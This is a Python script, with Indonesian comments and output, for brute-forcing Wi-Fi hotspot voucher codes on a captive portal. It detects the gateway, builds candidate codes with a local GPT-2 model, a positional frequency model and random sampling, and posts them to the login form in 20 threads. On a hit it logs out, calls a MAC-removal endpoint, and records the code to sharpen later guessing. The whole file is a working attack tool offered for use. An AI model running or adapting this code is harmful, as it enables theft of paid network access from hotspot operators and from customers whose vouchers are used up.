#!/usr/bin/env python3
import os
import random
import string
import yaml
import numpy as np
from pathlib import Path
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests
import platform
import subprocess
import re
from transformers import AutoTokenizer, AutoModelForCausalLM
import torch
from bs4 import BeautifulSoup

# ---------- Gateway & MAC Detection ----------
def get_default_gateway():
    if platform.system().lower() == "windows":
        try:
            output = subprocess.check_output("ipconfig", shell=True, text=True, encoding="utf-8")
            for line in output.splitlines():
                if "Default Gateway" in line and ":" in line:
                    gw = line.split(":")[-1].strip()
                    if gw: return gw
        except Exception as e:
            print(f"[WARN] Gagal deteksi gateway via ipconfig: {e}")
    if platform.system().lower() in ["linux", "darwin"]:
        try:
            output = subprocess.check_output("ip route", shell=True, text=True, encoding="utf-8")
            for line in output.splitlines():
                if line.startswith("default"):
                    parts = line.split()
                    gw = parts[2]
                    return gw
        except Exception as e:
            print(f"[WARN] Gagal deteksi gateway via ip route: {e}")
    return None

def get_mac_address():
    try:
        import getmac
        return getmac.get_mac_address()
    except ImportError:
        if platform.system().lower() == "windows":
            output = subprocess.check_output("getmac", shell=True, encoding="utf-8")
            macs = re.findall(r"([0-9A-Fa-f]{2}[:-]){5}[0-9A-Fa-f]{2}", output)
            return macs[0] if macs else None
        else:
            output = subprocess.check_output("ifconfig", shell=True, encoding="utf-8")
            macs = re.findall(r"([0-9A-Fa-f]{2}[:-]){5}[0-9A-Fa-f]{2}", output)
            return macs[0] if macs else None
    return None

# ---------- Config Loader ----------
def load_config(path="config.yaml"):
    default_gateway = get_default_gateway() or "127.0.0.1"
    default_url = f"http://{default_gateway}:8080"
    config = {
        "portal_url": default_url,
        "voucher_length": 8,
        "attempts": 500,
        "threads_count": 20,
        "voucher_price": 10000,
        "mac_remove_endpoint": "/remove_mac?mac={mac}",
        "logout_endpoint": "/logout",
        "form_user_field": "voucher",
        "fail_string": "login gagal",
        "voucher_history": "voucher_history.txt"
    }
    if os.path.exists(path):
        try:
            cfg_yaml = yaml.safe_load(Path(path).read_text())
            config.update(cfg_yaml)
        except Exception as e:
            print(f"[WARN] Gagal baca config YAML: {e}")
    else:
        with open(path, "w") as f:
            yaml.dump(config, f)
        print(f"[INFO] Config default dibuat: {path}")
    return config

# ---------- Load Data Historis ----------
def load_voucher_history(file_path="voucher_history.txt"):
    if not os.path.exists(file_path):
        return []
    with open(file_path) as f:
        codes = [line.strip() for line in f if line.strip()]
    return codes

# ---------- One-hot Encoding ----------
def onehot_encode(code, charset):
    arr = np.zeros((len(code), len(charset)), dtype=np.float32)
    for i, c in enumerate(code):
        if c in charset:
            arr[i, charset.index(c)] = 1.0
    return arr

def preprocess_dataset(codes, charset):
    return np.array([onehot_encode(code, charset) for code in codes])

# ---------- Probabilitas ML Sederhana ----------
def simple_prob_model(codes, charset):
    n_pos = len(codes[0])
    probs = np.zeros((n_pos, len(charset)))
    for code in codes:
        for i, c in enumerate(code):
            if c in charset:
                probs[i, charset.index(c)] += 1
    probs = probs / np.maximum(probs.sum(axis=1, keepdims=True), 1)
    return probs

def score_code(code, probs, charset):
    p = 1.0
    for i, c in enumerate(code):
        idx = charset.index(c) if c in charset else 0
        p *= probs[i, idx]
    return p

# ---------- GPT2 Voucher Generator ----------
class GPT2VoucherGenerator:
    def __init__(self, model_path="./gpt2-local", device=None):
        if device is None:
            device = "cuda" if torch.cuda.is_available() else "cpu"
        print(f"[INFO] Loading GPT2 model from local path: {model_path} on device {device} ...")
        self.tokenizer = AutoTokenizer.from_pretrained(model_path, local_files_only=True)
        self.model = AutoModelForCausalLM.from_pretrained(model_path, local_files_only=True)
        self.model.to(device)
        self.device = device

    def generate(self, length=8):
        # Prompt kosong, model generate full kode
        input_ids = self.tokenizer('', return_tensors="pt").input_ids.to(self.device)
        output = self.model.generate(
            input_ids,
            max_length=length,
            do_sample=True,
            temperature=1.5,
            top_k=80,
            top_p=0.98,
            pad_token_id=self.tokenizer.eos_token_id
        )
        generated = self.tokenizer.decode(output[0], skip_special_tokens=True)
        voucher_pattern = rf"[a-zA-Z0-9]{{{length}}}"
        match = re.search(voucher_pattern, generated)
        if match:
            return match.group(0)
        result = re.sub(r"\W", "", generated)
        chars = string.ascii_letters + string.digits
        if len(result) >= length:
            return result[:length]
        else:
            fill = ''.join(random.choices(chars, k=length-len(result)))
            return result + fill

# ---------- Deep Learning Generator (dummy, bisa diganti model sendiri) ----------
def dl_generate(length, charset):
    # Ini placeholder, jika ada model LSTM/Transformer sendiri bisa diintegrasikan di sini
    # Sementara: random sampling dengan distribusi charset
    return ''.join(random.choices(charset, k=length))

# ---------- Generate Kandidat Gabungan GPT2, ML, DL, Random ----------
def random_voucher(length, charset):
    return ''.join(random.choices(charset, k=length))

def generate_candidates(probs, charset, length, total, generator=None):
    candidates = set()
    for i in range(total):
        if generator and i % 4 == 0:
            code = generator.generate(length=length)
        elif probs is not None and i % 4 == 1:
            code = ''
            for pos in range(length):
                c = random.choices(charset, weights=probs[pos], k=1)[0]
                code += c
        elif i % 4 == 2:
            code = dl_generate(length, charset)
        else:
            code = random_voucher(length, charset)
        candidates.add(code)
    return list(candidates)

def prioritize_candidates(candidates, probs, charset):
    scored = [(code, score_code(code, probs, charset)) for code in candidates]
    scored.sort(key=lambda x: x[1], reverse=True)
    return [code for code, _ in scored]

# ---------- Brute Force Multithread ----------
def try_voucher(code, portal_url, form_field, session, mac_addr, config):
    try:
        r = session.get(portal_url, timeout=5, allow_redirects=True)
        form_template = {form_field: ""}
        try:
            soup = BeautifulSoup(r.text, "html.parser")
            form = soup.find("form")
            if form:
                inputs = form.find_all("input")
                for inp in inputs:
                    name = inp.get("name")
                    value = inp.get("value", "")
                    if name: form_template[name] = value
        except Exception:
            pass
        data = form_template.copy()
        data[form_field] = code
        r = session.post(portal_url, data=data, timeout=5, allow_redirects=True)
        if "login berhasil" in r.text.lower() or "internet aktif" in r.text.lower() or "sukses" in r.text.lower():
            print(f"[VALID] Voucher {code} BERHASIL login!")
            # Optional: logout dan hapus MAC
            logout_url = portal_url.rstrip("/") + config.get("logout_endpoint", "/logout")
            try:
                session.get(logout_url, timeout=5)
            except Exception:
                pass
            if mac_addr:
                remove_url = portal_url.rstrip("/") + config.get("mac_remove_endpoint", "/remove_mac?mac={mac}").replace("{mac}", mac_addr)
                try:
                    session.get(remove_url, timeout=5)
                except Exception:
                    pass
            return code
        else:
            print(f"[-] Voucher {code} tidak valid.")
    except Exception as e:
        print(f"[!] Error voucher {code}:", e)
    return None

def multithread_bruteforce(candidates, portal_url, form_field, mac_addr, config, threads_count=20):
    valid_voucher = None
    with ThreadPoolExecutor(max_workers=threads_count) as executor:
        futures = [executor.submit(try_voucher, code, portal_url, form_field, requests.Session(), mac_addr, config) for code in candidates]
        for future in as_completed(futures):
            result = future.result()
            if result:
                valid_voucher = result
                print(f"[SUCCESS] Voucher valid ditemukan: {valid_voucher}")
                break
    return valid_voucher

def update_history(valid_code, file_path="voucher_history.txt"):
    with open(file_path, "a") as f:
        f.write(valid_code + "\n")

# ---------- Main Pipeline ----------
def main():
    config = load_config()
    voucher_length = int(input(f"Panjang kode voucher (default {config['voucher_length']}): ") or config['voucher_length'])
    print(f"[INFO] Panjang voucher: {voucher_length} (tanpa prefix, semua karakter dicari)")
    portal_url = input(f"URL portal login voucher (default {config['portal_url']}): ").strip() or config['portal_url']
    attempts = int(input(f"Jumlah kandidat (default {config['attempts']}): ") or config['attempts'])
    threads_count = int(input(f"Jumlah thread (default {config['threads_count']}): ") or config['threads_count'])
    form_field = config["form_user_field"]
    charset = string.ascii_letters + string.digits
    mac_addr = get_mac_address()

    # Step 1: Load history
    codes = load_voucher_history(config["voucher_history"])
    if codes:
        print(f"[INFO] Data historis ditemukan: {len(codes)} kode")
    else:
        print("[INFO] Tidak ada data historis, gunakan probabilitas uniform.")

    # Step 2 & 3: Preprocess & ML Probabilitas
    if codes:
        probs = simple_prob_model(codes, charset)
    else:
        probs = np.ones((voucher_length, len(charset))) / len(charset)

    # Step 4: Load GPT2 generator lokal
    generator = GPT2VoucherGenerator(model_path="./gpt2-local")

    # Step 5: Generate candidates (gabungan GPT2, ML, DL, random)
    candidates = generate_candidates(probs, charset, voucher_length, attempts, generator)

    # Step 6: Prioritize
    candidates = prioritize_candidates(candidates, probs, charset)
    print(f"[INFO] Mulai brute force {len(candidates)} kandidat dengan {threads_count} thread ...")

    # Step 7: Multithread brute force
    valid_voucher = multithread_bruteforce(candidates, portal_url, form_field, mac_addr, config, threads_count)

    # Step 8: Update
    if valid_voucher:
        print(f"[RESULT] Voucher valid: {valid_voucher}")
        update_history(valid_voucher, config["voucher_history"])
    else:
        print("[RESULT] Tidak ada voucher valid ditemukan.")

if __name__ == "__main__":
    main()